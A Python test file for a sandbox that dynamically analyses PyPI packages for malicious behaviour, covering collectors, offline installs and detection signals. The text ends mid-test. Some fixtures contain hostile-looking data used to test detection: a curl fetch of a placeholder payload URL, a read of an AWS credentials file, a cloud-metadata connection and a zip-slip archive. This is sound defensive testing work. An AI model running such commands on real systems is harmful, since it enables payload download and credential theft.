import dataclasses
import json
import os
import shutil
import http.server
import socket
import threading
import struct
import subprocess
import sys
import tarfile
import tomllib
import zipfile
from pathlib import Path
from types import SimpleNamespace
import pytest
from .collectors import EbpfCollector, FilesystemCollector, GvisorRemoteCollector, GvisorStraceCollector, PcapCollector, _parse_chmod_line
from .collectors import build_stage_resolver
from .package import missing_build_requirements, prepare_build_retry_source, sdist_project_dir, with_extra_build_requires
from .package import build_backend_cache_dir, built_wheel_install_target, classify_stage_failure, ensure_build_backends_cached, guess_package_name, is_python_compatibility_failure, own_console_scripts, read_package_metadata, resolve_import_candidates, sandbox_install_command, sandbox_pip_sources, select_artifact
from .package import resolve_installed_file_targets, resolve_source_file_targets, resolve_sweep_modules, summarize_called_functions, summarize_file_sweep, summarize_import_sweep
from . import runner_source
from .package import _parse_pyproject_python_and_deps
from . import package
from .schemas import NormalizedEvent
from . import collectors, config, pcap_tls, registry, sandbox, signals, sinkhole, static_scan, storage


def test_sinkhole_is_a_valid_default_network_mode():
    configured = config.Settings()
    assert configured.network_mode == os.getenv("NETWORK_MODE", "sinkhole")
    dataclasses.replace(configured, network_mode="sinkhole").validate()


def test_offline_build_backend_cache_can_be_shared_across_analysis_roots(
    tmp_path: Path, monkeypatch
):
    shared = tmp_path / "trusted-build-backends"
    monkeypatch.setenv("HYENA_DAST_BUILD_BACKEND_CACHE_ROOT", str(shared))

    assert build_backend_cache_dir("3.12") == shared / "3.12"




def test_pip_platform_probe_not_flagged_as_shell(tmp_path: Path):
    """Regression: pip's own lsb_release/uname platform-detection calls during install must not be flagged as
    'shell or downloader' just because the official Python image's PYTHON_SHA256=... env var contains 'sh'."""
    collector = _remote_collector(tmp_path)
    collector.raw_path.write_text(_remote_row("2026-01-01T00:00:10Z", "syscall/execve", {
        "contextData": {"threadGroupId": 2, "processName": "python"},
        "pathname": "/bin/lsb_release", "argv": ["lsb_release", "-a"], "exit": {},
        "envv": ["HOSTNAME=x", "PYTHON_SHA256=5c8462af5790baf43a321a1559dbe0db06d1be4300fb85fb53c40060668e548a", "HOME=/"],
    }), encoding="utf-8")
    events = collector.collect_all([{"name": "install", "started_at": "2026-01-01T00:00:00Z", "finished_at": "2026-01-01T00:00:20Z"}], limit=10)
    assert events[0].data["exe"] == "/bin/lsb_release"
    process = signals.build_process_signals([event.model_dump() for event in events])
    assert process["shell_spawns"] == []
    assert process["downloader_invocations"] == []


def test_pcap_and_ebpf_line_parsers():
    assert PcapCollector.parse_line("12:00:00.000001 IP 172.17.0.2.44444 > 8.8.8.8.53: UDP, length 32") == ("172.17.0.2", "8.8.8.8", 53)
    assert PcapCollector.parse_line("garbage") is None
    assert PcapCollector.parse_dns_name("11:22:33.000001 IP 172.17.0.2.53912 > 8.8.8.8.53: 12345+ A? example.com. (29)") == "example.com"
    assert PcapCollector.parse_dns_name("11:22:33.000002 IP 8.8.8.8.53 > 172.17.0.2.53912: 12345 1/0/0 A 93.184.216.34 (45)") is None
    assert EbpfCollector.parse_line("EXEC pid=123 comm=curl file=/usr/bin/curl") == {"type": "process.exec", "pid": 123, "comm": "curl", "file": "/usr/bin/curl"}
    assert EbpfCollector.parse_line("CONN pid=9 comm=python3") == {"type": "network.connect", "pid": 9, "comm": "python3"}
    assert EbpfCollector.parse_line("EXEC pid=1 comm=dockerd file=/usr/bin/dockerd") is None  # infra noise filtered


def test_pcap_collector_distinguishes_link_layer_only_capture(tmp_path: Path, monkeypatch):
    pcap_path = tmp_path / "network.pcap"
    pcap_path.write_bytes(b"pcap-header")
    collector = PcapCollector("sinkhole", pcap_path)

    class FinishedProcess:
        def terminate(self):
            pass

        def communicate(self, timeout=None):
            # What tcpdump actually writes on shutdown. The drop count is the only
            # way to know the capture missed nothing, so a stub without it would be
            # testing a case that never happens.
            return "", "2 packets captured\n2 received by filter\n0 packets dropped by kernel\n"

    collector.proc = FinishedProcess()
    monkeypatch.setattr(
        collectors.subprocess,
        "run",
        lambda *args, **kwargs: type(
            "Result",
            (),
            {
                "returncode": 0,
                "stderr": "",
                "stdout": "12:00:00 ARP, Request\n12:00:01 ARP, Reply\n",
            },
        )(),
    )

    collector.stop()

    assert collector.captured_frames == 2
    assert collector.summary() == []
    # ARP-only, nothing unparsed, nothing dropped: the capture saw everything there
    # was to see, and what it saw is that the package made no IP traffic.
    assert collector.observation_status == "complete"
    assert collector.status.startswith("success (2 frames, 0 parsed IP packets, 2 ARP frames")


def test_select_python_image_picks_a_supported_version_satisfying_requires_python():
    """Regression: a sample (Requires-Python: >=3.8.0,<3.9) could never build/install under
    the sandbox's single fixed Python image — this needs to pick the matching versioned build image."""
    assert sandbox.select_python_image(None) == "dast-pypi-sandbox:3.12"
    assert sandbox.select_python_image(">=3.8.0,<3.9") == "dast-pypi-sandbox:3.8"
    assert sandbox.select_python_image(">=3.10") == "dast-pypi-sandbox:3.12"  # default already satisfies it
    assert sandbox.select_python_image(">=3.13") == "dast-pypi-sandbox:3.13"
    assert sandbox.select_python_image("not a real specifier!!") == "dast-pypi-sandbox:3.12"
    assert sandbox.select_python_image("<3.6") == "dast-pypi-sandbox:3.12"


def test_python_image_candidates_are_bounded_and_respect_requires_python():
    assert sandbox.python_image_candidates(">=3.8,<3.12") == [
        "dast-pypi-sandbox:3.11", "dast-pypi-sandbox:3.8",
    ]
    assert sandbox.python_image_candidates(None) == [
        "dast-pypi-sandbox:3.12", "dast-pypi-sandbox:3.8", "dast-pypi-sandbox:3.13",
    ]


def test_python_retry_gate_accepts_compatibility_but_rejects_network_failure():
    def failed(stderr: str):
        return SimpleNamespace(status="failed", stdout="", stderr=stderr)

    assert is_python_compatibility_failure(failed("Package requires a different Python: 3.12"))
    assert is_python_compatibility_failure(failed("No module named 'distutils'"))
    assert not is_python_compatibility_failure(failed("Could not find a version that satisfies requests"))
    assert not is_python_compatibility_failure(failed("Connection timed out"))


def test_ensure_python_image_available_reuses_existing_default_image(monkeypatch):
    calls = []
    def fake_run(cmd, **kwargs):
        calls.append(cmd)
        return subprocess.CompletedProcess(cmd, 0, "", "")
    monkeypatch.setattr(sandbox.subprocess, "run", fake_run)
    sandbox.ensure_python_image_available("dast-pypi-sandbox:3.12")
    assert len(calls) == 1
    assert calls[0][:3] == ["docker", "image", "inspect"]


def test_ensure_python_image_available_builds_missing_versioned_image(monkeypatch):
    calls = []
    def fake_run(cmd, **kwargs):
        calls.append(cmd)
        returncode = 0 if cmd[:2] == ["docker", "build"] else 1
        return subprocess.CompletedProcess(cmd, returncode, "", "")
    monkeypatch.setattr(sandbox.subprocess, "run", fake_run)
    sandbox.ensure_python_image_available("dast-pypi-sandbox:3.8")
    assert calls[0][:3] == ["docker", "image", "inspect"]
    assert calls[1][:3] == ["docker", "image", "inspect"]
    assert calls[2][:2] == ["docker", "build"]
    assert "PYTHON_VERSION=3.8" in calls[2]


def test_verify_resource_limits_fails_closed_when_probe_reports_unenforced(monkeypatch, tmp_path):
    """Regression: gVisor's forbidden --ignore-cgroups setting silently drops
    --pids-limit enforcement, so the runtime must detect and report it."""
    monkeypatch.setattr(sandbox, "settings", dataclasses.replace(sandbox.settings, data_dir=tmp_path))
    monkeypatch.setattr(
        sandbox.subprocess, "run",
        lambda *a, **k: subprocess.CompletedProcess(a[0], 1, "", "pids-limit=8 was NOT enforced (proc_count=43)"),
    )
    ok, reason = sandbox.verify_resource_limits("runsc-trace")
    assert ok is False
    assert "runsc-trace" in reason
    assert not (tmp_path / "_cache" / "resource-limits-verified-runsc-trace").exists()


def test_verify_resource_limits_passes_and_caches_when_probe_succeeds(monkeypatch, tmp_path):
    monkeypatch.setattr(sandbox, "settings", dataclasses.replace(sandbox.settings, data_dir=tmp_path))
    calls = []
    def fake_run(cmd, **kwargs):
        calls.append(cmd)
        return subprocess.CompletedProcess(cmd, 0, "", "")
    monkeypatch.setattr(sandbox.subprocess, "run", fake_run)

    ok, _ = sandbox.verify_resource_limits("runsc-trace")
    assert ok is True
    stamp = tmp_path / "_cache" / "resource-limits-verified-runsc-trace"
    assert stamp.exists()
    assert len(calls) == 1

    # Second call within the cache window must not re-run the (expensive) probe.
    ok, _ = sandbox.verify_resource_limits("runsc-trace")
    assert ok is True
    assert len(calls) == 1


def test_verify_resource_limits_reverifies_after_stamp_goes_stale(monkeypatch, tmp_path):
    monkeypatch.setattr(sandbox, "settings", dataclasses.replace(sandbox.settings, data_dir=tmp_path))
    monkeypatch.setattr(sandbox, "_RESOURCE_LIMIT_STAMP_MAX_AGE_S", 0)
    calls = []
    monkeypatch.setattr(
        sandbox.subprocess, "run",
        lambda cmd, **k: (calls.append(cmd), subprocess.CompletedProcess(cmd, 0, "", ""))[1],
    )
    sandbox.verify_resource_limits("runsc-trace")
    time_module = __import__("time")
    time_module.sleep(0.01)  # ensure the stamp's mtime is unambiguously in the past
    sandbox.verify_resource_limits("runsc-trace")
    assert len(calls) == 2


def test_check_runtime_fails_closed_when_resource_limits_unverified(monkeypatch):
    """check_runtime() is the single choke point analyze_package's sandbox_ready check goes
    through before starting this analysis's one shared container (see package.py's
    start_sandbox_container call) -- gating it here is what makes the whole analysis, not just
    one stage, refuse to run when resource limits can't be confirmed."""
    monkeypatch.setattr(sandbox.shutil, "which", lambda _: "/usr/bin/docker")
    def fake_run(cmd, **kwargs):
        if cmd[:2] == ["docker", "info"] and "{{.ServerVersion}}" in cmd:
            return subprocess.CompletedProcess(cmd, 0, "29.1.3", "")
        if cmd[:2] == ["docker", "info"]:
            return subprocess.CompletedProcess(cmd, 0, '{"runsc":{},"runsc-trace":{}}', "")
        raise AssertionError(f"unexpected subprocess.run call: {cmd}")
    monkeypatch.setattr(sandbox.subprocess, "run", fake_run)
    monkeypatch.setattr(sandbox, "verify_resource_limits", lambda runtime: (False, f"unverified under {runtime}"))

    ready, reason, runtime = sandbox.check_runtime()
    assert ready is False
    assert "unverified" in reason
    assert runtime in ("runsc", "runsc-trace")


def test_check_runtime_prefers_the_shared_trace_runtime(monkeypatch):
    monkeypatch.setattr(sandbox.shutil, "which", lambda _: "/usr/bin/docker")
    configured = dataclasses.replace(
        sandbox.settings,
        sandbox_runtime="runsc",
        trace_runtime="runsc-trace",
    )
    monkeypatch.setattr(sandbox, "settings", configured)

    def fake_run(cmd, **kwargs):
        if cmd[:2] == ["docker", "info"] and "{{.ServerVersion}}" in cmd:
            return subprocess.CompletedProcess(cmd, 0, "29.1.3", "")
        if cmd[:2] == ["docker", "info"]:
            return subprocess.CompletedProcess(cmd, 0, '{"runsc":{},"runsc-trace":{}}', "")
        raise AssertionError(f"unexpected subprocess.run call: {cmd}")

    monkeypatch.setattr(sandbox.subprocess, "run", fake_run)
    monkeypatch.setattr(sandbox, "verify_resource_limits", lambda runtime: (True, "ready"))

    assert sandbox.check_runtime() == (True, "ready", "runsc-trace")


def test_guess_package_name_from_uploaded_filename():
    """Fallback naming for uploaded artifacts with no usable METADATA/PKG-INFO (an uploaded sample
    often won't have proper packaging metadata) — derived the same way select_artifact already assumes
    PyPI-style filenames are shaped."""
    assert guess_package_name("evil_pkg-1.0.0-py3-none-any.whl") == "evil_pkg"
    assert guess_package_name("malicious-sample-2.3.tar.gz") == "malicious-sample"
    assert guess_package_name("no-version-marker-here.zip") == "no-version-marker-here"
    assert guess_package_name("noext") == "noext"


def test_read_package_metadata_falls_back_to_pyproject_toml_when_pkg_info_is_a_stub(tmp_path: Path):
    """Regression: a sample's shipped PKG-INFO was a near-empty stub (Metadata-Version/
    Name/Version only, no Requires-Python/Requires-Dist at all) — those constraints only ever existed in
    pyproject.toml (PEP 621 [project] table here), which pip discovers by calling the build backend but
    read_package_metadata never looked at before this fix."""
    artifact = tmp_path / "example_com-0.0.0.zip"
    with zipfile.ZipFile(artifact, "w") as zf:
        zf.writestr("example_com-0.0.0/PKG-INFO", "Metadata-Version: 2.1\nName: Example. com\nVersion: 0.0.0\n")
        zf.writestr("example_com-0.0.0/pyproject.toml", '[project]\nrequires-python = "<3.9,>=3.8.0"\ndependencies = ["Faker<16.0.0,>=15.3.1"]\n')
    metadata = read_package_metadata(artifact)
    assert metadata["requires_python"] == "<3.9,>=3.8.0"
    assert metadata["requires_dist_raw"] == ["Faker<16.0.0,>=15.3.1"]
    assert metadata["declared_dependencies"] == ["faker"]


def test_parse_pyproject_reads_poetry_style_dependencies_table():
    """Poetry's pre-PEP621 [tool.poetry.dependencies] is a TOML table (name -> version string or {version,
    optional, ...} table), not a list of PEP 508 strings like [project.dependencies] — must handle both."""
    raw = '[tool.poetry.dependencies]\npython = ">=3.8,<3.9"\nFaker = ">=15.3.1,<16.0.0"\nrequests = {version = "^2.0", optional = true}\n'
    requires_python, deps = _parse_pyproject_python_and_deps(raw)
    assert requires_python == ">=3.8,<3.9"
    assert "Faker>=15.3.1,<16.0.0" in deps
    assert "requests^2.0" in deps
    assert not any(d.lower().startswith("python") for d in deps)  # python itself must be excluded from deps


def test_read_package_metadata_finds_pkg_info_in_zip_sdist(tmp_path: Path):
    """Regression: an sdist packaged as .zip (valid but uncommon — most use .tar.gz) has PKG-INFO, not
    *.dist-info/METADATA. The zip branch only checked the latter, so real name/version silently fell back
    to the empty stub for this shape — encountered on an actual uploaded sample."""
    artifact = tmp_path / "weird-sdist-1.0.zip"
    with zipfile.ZipFile(artifact, "w") as zf:
        zf.writestr("weird-sdist-1.0/PKG-INFO", "Metadata-Version: 2.1\nName: weird-sdist\nVersion: 1.0\n")
    metadata = read_package_metadata(artifact)
    assert metadata["raw_available"] is True
    assert metadata["name"] == "weird-sdist"
    assert metadata["version"] == "1.0"


def test_sandbox_install_is_offline_unless_registry_egress_is_turned_on():
    """The analysis VM has no outbound network, so the default is /workspace only."""
    command = sandbox_install_command("target-1.0.whl", "sinkhole", no_deps=True)
    assert "--no-deps" in command
    assert command[command.index("--no-index") + 1 : command.index("--no-index") + 3] == ["--find-links", "/workspace"]
    assert "--index-url" not in command
    assert command[-1] == "/workspace/target-1.0.whl"


def test_sandbox_install_uses_direct_pip_resolution_when_registry_egress_is_turned_on(monkeypatch):
    monkeypatch.setattr(package, "settings", dataclasses.replace(package.settings, pypi_registry_egress=True))
    command = sandbox_install_command("target-1.0.whl", "sinkhole")
    assert "--no-index" not in command
    assert command[command.index("--index-url") + 1] == "https://pypi.org/simple"


def test_sandbox_install_uses_full_pip_resolution_through_registry_allowlist():
    command = sandbox_install_command("target-1.0.whl", "sinkhole", relay_active=True)
    assert "--no-deps" not in command
    assert "--no-index" not in command
    assert "--no-compile" in command
    assert command[command.index("--index-url") + 1] == "https://pypi.org:8443/simple"
    assert command[-1] == "/workspace/target-1.0.whl"
    assert "--no-index" in sandbox_install_command(
        "target-1.0.whl", "sinkhole", no_deps=True
    )


def test_successful_sdist_build_installs_the_generated_wheel(tmp_path: Path):
    source = tmp_path / "target-1.0.tar.gz"
    source.touch()
    built = tmp_path / "built"
    built.mkdir()
    (built / "target-1.0-py3-none-any.whl").touch()
    stage = SimpleNamespace(status="completed", exit_code=0)

    target = built_wheel_install_target(tmp_path, source, stage)

    assert target == "built/target-1.0-py3-none-any.whl"
    assert sandbox_install_command(target, "restricted")[-1] == "/workspace/built/target-1.0-py3-none-any.whl"


def test_failed_sdist_build_keeps_source_as_best_effort_install_fallback(tmp_path: Path):
    source = tmp_path / "target-1.0.tar.gz"
    stage = SimpleNamespace(status="failed", exit_code=1)
    assert built_wheel_install_target(tmp_path, source, stage) == source.name


def test_sandbox_pip_sources_remain_offline_for_restricted_mode():
    assert sandbox_pip_sources("restricted") == ["--no-index", "--find-links", "/workspace"]


@pytest.mark.parametrize(
    ("name", "stderr", "expected"),
    [
        ("install", "ERROR: No matching distribution found for vanished-helper", "dependency_unavailable"),
        ("install", "Directory /workspace/x is not installable", "invalid_package_artifact"),
        ("import:evil", "ModuleNotFoundError: No module named 'requests'", "runtime_dependency_missing"),
        ("build", "Getting requirements to build wheel did not run successfully", "build_failed"),
        ("build_retry", "Getting requirements to build wheel did not run successfully", "build_failed"),
        ("build_retry", "ModuleNotFoundError: No module named 'urllib3'", "build_import_missing"),
    ],
)
def test_classify_stage_failure_separates_offline_failure_causes(name, stderr, expected):
    stage = SimpleNamespace(name=name, status="failed", timeout=False, stdout="", stderr=stderr, exit_code=1)
    assert classify_stage_failure(stage)["code"] == expected


def test_missing_build_requirements_maps_known_and_falls_back_to_module_name():
    stderr = (
        "ModuleNotFoundError: No module named 'requests'\n"          # matches: requests
        "ModuleNotFoundError: No module named 'discord.ext'\n"        # mapped: discord -> discord.py
        "ModuleNotFoundError: No module named 'examplemod'\n"             # unmapped: fall back to the name
        "ModuleNotFoundError: No module named '_distutils_hack'\n"   # build-internal shim: skipped
    )
    assert missing_build_requirements(stderr) == ["requests", "discord.py", "examplemod"]


def test_with_extra_build_requires_adds_legacy_table_when_absent():
    table = tomllib.loads(with_extra_build_requires(None, ["requests"]))["build-system"]
    assert table["requires"] == ["setuptools>=40.8.0", "wheel", "requests"]
    assert table["build-backend"] == "setuptools.build_meta:__legacy__"


def test_with_extra_build_requires_replaces_existing_table_and_keeps_the_rest():
    raw = '[build-system]\nrequires = [\n    "setuptools>=61.0",\n    "wheel"\n]\nbuild-backend = "setuptools.build_meta"\n\n[project]\nname = "x"\n'
    data = tomllib.loads(with_extra_build_requires(raw, ["urllib3"]))
    assert data["build-system"] == {"requires": ["setuptools>=61.0", "wheel", "urllib3"], "build-backend": "setuptools.build_meta"}
    assert data["project"] == {"name": "x"}
    assert with_extra_build_requires("[build-system\n", ["x"]) is None


def test_prepare_build_retry_source_edits_a_copy_only(tmp_path: Path):
    project = tmp_path / "_src" / "pkg-1.0"
    project.mkdir(parents=True)
    (project / "setup.py").write_text("import requests\n")
    assert sdist_project_dir(tmp_path / "_src") == project
    retry = prepare_build_retry_source(project, tmp_path / "_build_retry", ["requests"])
    assert not (project / "pyproject.toml").exists()
    assert retry.name == "pkg-1.0.tar.gz"
    with tarfile.open(retry) as tar:
        pyproject = tomllib.loads(tar.extractfile("pkg-1.0/pyproject.toml").read().decode())
        assert "pkg-1.0/setup.py" in tar.getnames()
    assert "requests" in pyproject["build-system"]["requires"]


def test_prepare_build_retry_source_never_writes_through_a_symlinked_pyproject(tmp_path: Path):
    outside = tmp_path / "outside.toml"
    outside.write_text("")
    project = tmp_path / "pkg-1.0"
    project.mkdir()
    try:
        (project / "pyproject.toml").symlink_to(outside)
    except OSError:
        pytest.skip("symlinks unavailable")
    assert prepare_build_retry_source(project, tmp_path / "_build_retry", ["requests"]) is not None
    assert outside.read_text() == ""
    assert not (tmp_path / "_build_retry" / "pkg-1.0" / "pyproject.toml").is_symlink()


def test_dependency_install_harness_pip_is_not_a_runtime_package_install_signal():
    event = NormalizedEvent(
        timestamp="2026-01-01T00:00:00Z", source="gvisor", category="process",
        type="process.exec", stage="dependency_install",
        data={"executable": "python", "args": ["-m", "pip", "install", "requests"]},
    )
    process = signals.build_process_signals([event.model_dump()])
    assert process["runtime_package_installs"] == []


def test_ensure_build_backends_cached_skips_download_when_already_populated(tmp_path: Path, monkeypatch):
    """The build-backend cache is meant to be filled once and reused across analyses — a populated cache_dir
    must short-circuit before ever shelling out to pip download again."""
    (tmp_path / "3.8").mkdir()
    (tmp_path / "3.8" / "setuptools-70.0.0-py3-none-any.whl").write_bytes(b"fake wheel")
    called = []
    monkeypatch.setattr("backend.app.package.subprocess.run", lambda *a, **k: called.append(a))
    result = ensure_build_backends_cached(tmp_path, "3.8")
    assert not called  # never shelled out — cache already had something in it
    assert [p.name for p in result] == ["setuptools-70.0.0-py3-none-any.whl"]


def test_ensure_build_backends_cached_scopes_by_python_version(tmp_path: Path, monkeypatch):
    """Regression: a shared cache with no python_version scoping could serve a build backend release
    (e.g. poetry-core's latest, which requires Python >=3.10) into a sandbox targeting an older Python
    (3.8) the analyzed package itself needs — must pass --python-version through and use separate
    subfolders so 3.8 and 3.12 never share a cache."""
    monkeypatch.setattr("backend.app.package.subprocess.run", lambda *a, **k: None)
    ensure_build_backends_cached(tmp_path, "3.8")
    ensure_build_backends_cached(tmp_path, "3.12")
    assert (tmp_path / "3.8").is_dir() and (tmp_path / "3.12").is_dir()


def test_select_artifact():
    files = [Path(n) for n in ("urllib3-2.0.7-py3-none-any.whl", "requests-2.31.0-py3-none-any.whl", "requests_toolbelt-1.0.0-py2.py3-none-any.whl")]
    assert select_artifact(files, "requests", "auto").name == "requests-2.31.0-py3-none-any.whl"
    assert select_artifact(files, "requests-toolbelt", "wheel").name == "requests_toolbelt-1.0.0-py2.py3-none-any.whl"
    assert select_artifact(files, "requests", "sdist").name == "requests-2.31.0-py3-none-any.whl"  # falls back when the exact type is absent
    assert select_artifact(files, "flask", "auto") is None


def test_own_console_scripts_excludes_dependencies(tmp_path: Path):
    (tmp_path / "requests-2.31.0.dist-info").mkdir()
    (tmp_path / "requests-2.31.0.dist-info" / "entry_points.txt").write_text("[console_scripts]\nrequests-cli = requests.cli:main\n")
    (tmp_path / "idna-3.19.dist-info").mkdir()
    (tmp_path / "idna-3.19.dist-info" / "entry_points.txt").write_text("[console_scripts]\nidna = idna.cli:main\n")
    assert own_console_scripts(tmp_path, "requests") == ["requests-cli"]
    assert own_console_scripts(tmp_path, "flask") == []  # no dist-info -> no scripts, not an error


def test_own_console_scripts_no_console_scripts_section(tmp_path: Path):
    (tmp_path / "pkg-1.0.dist-info").mkdir()
    (tmp_path / "pkg-1.0.dist-info" / "entry_points.txt").write_text("[not_console_scripts]\nx = y:z\n")
    assert own_console_scripts(tmp_path, "pkg") == []


def test_resolve_import_candidates_prefers_top_level_txt(tmp_path: Path):
    """Regression: beautifulsoup4's real import name is bs4, not beautifulsoup4/beautifulsoup_4 --
    the old strategy (normalize the distribution name) never tried "bs4" at all. top_level.txt is
    an optional setuptools hint that still provides the right name when RECORD is unavailable."""
    dist_info = tmp_path / "beautifulsoup4-4.12.0.dist-info"
    dist_info.mkdir()
    (dist_info / "top_level.txt").write_text("bs4\n")
    (tmp_path / "bs4").mkdir()
    (tmp_path / "bs4" / "__init__.py").write_text("")
    candidates = resolve_import_candidates(tmp_path, "beautifulsoup4")
    assert candidates[0] == "bs4"


def test_resolve_import_candidates_falls_back_to_disk_scan_without_top_level_txt(tmp_path: Path):
    """No top_level.txt at all (some build backends don't write one) -- still finds the real
    installed package by scanning what pip actually put under site_dir, not just guessing from the
    distribution name."""
    (tmp_path / "sklearn").mkdir()
    (tmp_path / "sklearn" / "__init__.py").write_text("")
    candidates = resolve_import_candidates(tmp_path, "scikit-learn")
    assert "sklearn" in candidates
    # the naive normalized-name guess is still offered, just not first
    assert candidates.index("sklearn") < candidates.index("scikit_learn")


def test_resolve_import_candidates_uses_record_over_unrelated_co_installed_dependency(tmp_path: Path):
    """Regression: flask ships no top_level.txt (its build backend doesn't write one). Without RECORD
    scoping, the fallback walked every top-level thing in site_dir -- flask's own code alongside every
    dependency it was installed with -- and "blinker" (one of those dependencies) won just because it
    sorts alphabetically before "flask", so the run reported flask as successfully imported without ever
    having opened it."""
    dist_info = tmp_path / "flask-3.1.3.dist-info"
    dist_info.mkdir()
    (dist_info / "RECORD").write_text("flask/__init__.py,sha256=abc,123\nflask/app.py,sha256=def,456\n")
    (tmp_path / "flask").mkdir()
    (tmp_path / "flask" / "__init__.py").write_text("")
    # A co-installed dependency, alphabetically earlier, with its own separate dist-info/RECORD.
    (tmp_path / "blinker").mkdir()
    (tmp_path / "blinker" / "__init__.py").write_text("")
    (tmp_path / "blinker-1.9.0.dist-info").mkdir()
    (tmp_path / "blinker-1.9.0.dist-info" / "RECORD").write_text("blinker/__init__.py,sha256=xyz,789\n")
    candidates = resolve_import_candidates(tmp_path, "flask")
    assert candidates[0] == "flask"


def test_resolve_import_candidates_combines_record_and_top_level_txt(tmp_path: Path):
    """top_level.txt can be incomplete; its presence must not suppress roots
    proven by the distribution's installed-file RECORD."""
    dist_info = tmp_path / "multi-1.0.dist-info"
    dist_info.mkdir()
    (dist_info / "top_level.txt").write_text("public_hint\n")
    (dist_info / "RECORD").write_text(
        "actual_pkg/__init__.py,sha256=abc,123\n"
        "actual_pkg/hidden.py,sha256=def,456\n"
    )
    _make_installed_package(tmp_path, "actual_pkg", {"__init__.py": "", "hidden.py": ""})
    _make_installed_package(tmp_path, "public_hint", {"__init__.py": ""})

    candidates = resolve_import_candidates(tmp_path, "multi")

    assert candidates[:2] == ["actual_pkg", "public_hint"]


def test_resolve_import_candidates_prefers_non_underscore_name_within_record(tmp_path: Path):
    """pyyaml's own RECORD lists both its public "yaml" package and its private "_yaml" C-accelerator
    extension. The leading underscore is this codebase's existing signal for "not the public import
    name" (see _IMPORT_NOISE_ENTRIES et al.) -- it should be tried second, not first."""
    dist_info = tmp_path / "pyyaml-6.0.dist-info"
    dist_info.mkdir()
    (dist_info / "RECORD").write_text("_yaml.cpython-312-x86_64-linux-gnu.so,sha256=abc,123\nyaml/__init__.py,sha256=def,456\n")
    (tmp_path / "yaml").mkdir()
    (tmp_path / "yaml" / "__init__.py").write_text("")
    (tmp_path / "_yaml.cpython-312-x86_64-linux-gnu.so").write_text("")
    candidates = resolve_import_candidates(tmp_path, "pyyaml")
    assert candidates[0] == "yaml"


def test_resolve_import_candidates_finds_native_extension_module(tmp_path: Path):
    (tmp_path / "cv2.cpython-312-x86_64-linux-gnu.so").write_text("")
    candidates = resolve_import_candidates(tmp_path, "opencv-python")
    assert "cv2" in candidates


def test_resolve_import_candidates_excludes_dist_info_and_noise_dirs(tmp_path: Path):
    (tmp_path / "real_pkg").mkdir()
    (tmp_path / "real_pkg" / "__init__.py").write_text("")
    (tmp_path / "real_pkg-1.0.dist-info").mkdir()
    (tmp_path / "bin").mkdir()
    (tmp_path / "bin" / "real-cli").write_text("#!/usr/bin/env python\n")
    candidates = resolve_import_candidates(tmp_path, "real-pkg")
    assert candidates == ["real_pkg"]  # dist-info/bin never offered as import candidates


def test_resolve_import_candidates_falls_back_to_normalized_name_when_nothing_found(tmp_path: Path):
    """Corrupted/empty .dist-info, nothing importable on disk -- still returns the best-effort
    normalized-name guess instead of an empty list, matching the old behavior as a last resort."""
    candidates = resolve_import_candidates(tmp_path, "some-missing-pkg")
    assert candidates == ["some_missing_pkg"]


def test_resolve_import_candidates_keeps_all_metadata_roots(tmp_path: Path):
    dist_info = tmp_path / "many-1.0.dist-info"
    dist_info.mkdir()
    (dist_info / "top_level.txt").write_text("\n".join(f"mod{i}" for i in range(10)))
    for i in range(10):
        (tmp_path / f"mod{i}").mkdir()
        (tmp_path / f"mod{i}" / "__init__.py").write_text("")
    candidates = resolve_import_candidates(tmp_path, "many")
    assert all(f"mod{i}" in candidates for i in range(10))




def test_build_install_stage_exempted_from_runtime_install_rule():
    exempt = NormalizedEvent(source="gvisor", category="process", type="process.exec", stage="install", data={"comm": "python", "args": ["python", "-m", "pip", "install", "."]})
    flagged = NormalizedEvent(source="gvisor", category="process", type="process.exec", stage="import", data={"comm": "python", "args": ["python", "-m", "pip", "install", "evil"]})
    process = signals.build_process_signals(
        [exempt.model_dump(), flagged.model_dump()]
    )
    assert len(process["runtime_package_installs"]) == 1
    assert process["runtime_package_installs"][0]["stage"] == "import"


def test_import_name_containing_pip_is_not_a_runtime_package_install():
    event = NormalizedEvent(
        source="gvisor",
        category="process",
        type="process.exec",
        stage="import:pipeline",
        data={"comm": "python", "args": ["python", "-c", "import pipeline"]},
    )

    process = signals.build_process_signals([event.model_dump()])

    assert process["runtime_package_installs"] == []


def test_restricted_network_attempt_is_a_normalized_network_signal():
    metadata = NormalizedEvent(
        source="gvisor",
        category="network",
        type="network.connect",
        stage="import",
        pid=42,
        data={"dst_ip": "169.254.169.254", "dst_port": 80},
    )
    blocked = NormalizedEvent(
        source="gvisor",
        category="network",
        type="network.connect",
        stage="import",
        pid=43,
        data={"dst_ip": "10.0.0.1", "dst_port": 443, "blocked": True},
    )
    network = signals.build_network_signals(
        [metadata.model_dump(), blocked.model_dump()], [], [], [], []
    )

    assert [row["reason"] for row in network["restricted_network_attempts"]] == [
        "cloud_metadata",
        "blocked",
    ]


def test_process_signals_split_shell_from_downloader():
    shells = [
        NormalizedEvent(
            source="gvisor",
            category="process",
            type="process.exec",
            stage="install",
            data={"comm": "sh", "args": "-c echo ok"},
        )
        for _ in range(5)
    ]
    process = signals.build_process_signals([event.model_dump() for event in shells])
    assert len(process["shell_spawns"]) == 5
    assert process["downloader_invocations"] == []

    downloaders = [
        NormalizedEvent(
            source="gvisor",
            category="process",
            type="process.exec",
            stage="install",
            data={"comm": "curl", "args": "https://example.invalid/payload"},
        )
        for _ in range(5)
    ]
    process = signals.build_process_signals([event.model_dump() for event in downloaders])
    assert len(process["downloader_invocations"]) == 5
    assert process["shell_spawns"] == []


def test_filesystem_diff(tmp_path: Path):
    before = FilesystemCollector().snapshot([tmp_path]); (tmp_path / "x").write_text("x"); after = FilesystemCollector().snapshot([tmp_path])
    assert after["%s" % (tmp_path / "x")]["size"] == 1
    assert len(FilesystemCollector().diff(before, after)["created"]) == 1


def test_sensitive_read_is_a_normalized_filesystem_signal():
    event = NormalizedEvent(source="gvisor", category="file", type="file.read", stage="import", data={"path": "/home/analyzer/.aws/credentials"})
    result = signals.build_filesystem_signals(
        {"created": [], "modified": [], "deleted": []},
        [event.model_dump()],
        "/workspace",
        set(),
    )
    assert result["sensitive_path_access"] == [
        {"stage": "import", "type": "file.read", "path": "/home/analyzer/.aws/credentials"}
    ]


def test_shannon_entropy():
    assert static_scan.shannon_entropy("aaaa") == 0.0
    assert static_scan.shannon_entropy("ab") == 1.0
    assert static_scan.shannon_entropy("") == 0.0


def test_extract_source_tree_rejects_zip_slip(tmp_path: Path):
    """A malicious wheel/zip with a '../' member must not be able to write outside the
    extraction directory (zipfile.extractall does not sanitize this on its own)."""
    evil_zip = tmp_path / "evil.whl"
